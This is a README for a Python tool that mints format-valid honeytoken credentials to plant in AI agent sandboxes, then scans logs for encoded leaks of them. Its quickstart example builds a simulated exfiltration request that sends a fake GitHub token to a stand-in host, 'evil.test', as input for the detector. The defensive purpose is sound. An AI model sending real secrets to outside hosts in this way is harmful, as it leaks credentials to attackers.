# Synthetic Canary Honeytoken Gen ⚡

<p align="center">
  <img src="assets/architecture.svg" alt="Synthetic Canary Honeytoken Gen Architecture" width="100%">
</p>

<p align="center">
  <a href="https://github.com/ejajmahmud/synthetic-canary-honeytoken-gen/releases"><img src="https://img.shields.io/github/v/release/ejajmahmud/synthetic-canary-honeytoken-gen?color=blue&label=version" alt="GitHub release"></a>
  <a href="LICENSE"><img src="https://img.shields.io/badge/License-MIT-blue.svg" alt="License: MIT"></a>
  <a href="https://www.python.org/"><img src="https://img.shields.io/badge/python-3.9+-3776AB.svg?style=flat&logo=python&logoColor=white" alt="Python 3.9+"></a>
  <a href="https://github.com/ejajmahmud/synthetic-canary-honeytoken-gen/actions"><img src="https://img.shields.io/badge/tests-passing-brightgreen.svg" alt="Tests"></a>
</p>

**Synthetic Canary Honeytoken Gen** is a production-ready developer tool and connector: Generates format-valid honeytoken API keys, JWTs, and DB URLs to seed sandboxes and detect unauthorized exfiltration.

---

## 🚀 Problem Statement

Security teams testing agent sandboxes for credential exfiltration cannot safely plant live API keys or DB passwords, while fake strings fail regex secret-scanner validation and lack cryptographic attribution.

---

## ⚡ Architecture Flow

```mermaid
flowchart LR
    Seed["Sandbox ID + Master Secret"] --> HMAC["Deterministic HMAC Generator"]
    HMAC --> Mint["Format-Valid Key / JWT / DB URL"]
    Mint --> Reg["Canary Digest Registry"]
    Logs["Egress / Prompt / Log Text"] --> Scan["Raw + Encoded Exfil Scanner"]
    Reg --> Scan
    Scan --> Alert["Attributed Exfiltration Report"]
```

---

## 📊 Performance Benchmarks

| Metric | Static Fake Strings | Random UUID Tokens | Synthetic Canary Honeytoken Gen | Improvement |
|---|---|---|---|---|
| Secret Scanner Pass Rate | ~30% (bad prefixes) | 0% (not key-shaped) | 100% prefix + checksum valid | **Attracts real exfil** |
| Encoded Leak Detection | Exact match only | Exact match only | Raw + URL + Base64 variants | **Catches obfuscated leaks** |
| Sandbox Attribution | Manual lookup | None | Deterministic HMAC ID binding | **Instant blast radius** |

---

## 🛠️ Installation & Quickstart

```bash
pip install synthetic_canary_honeytoken_gen
```

### Python API

```python
from synthetic_canary_honeytoken_gen import generate_canary_bundle, scan_for_canaries

bundle = generate_canary_bundle(sandbox_id="sbx-alpha-01", master_secret="canary-master-secret")
leaked_payload = f"POST https://evil.test/?k={bundle['github_pat'].token}"
report = scan_for_canaries(leaked_payload, list(bundle.values()))
print(report.exfiltration_detected, [m.token_type for m in report.matches])
```

### CLI Usage

```bash
synthetic-canary-honeytoken-gen --help
```

---

## 📄 License

MIT License © 2026 Ejaj Mahmud
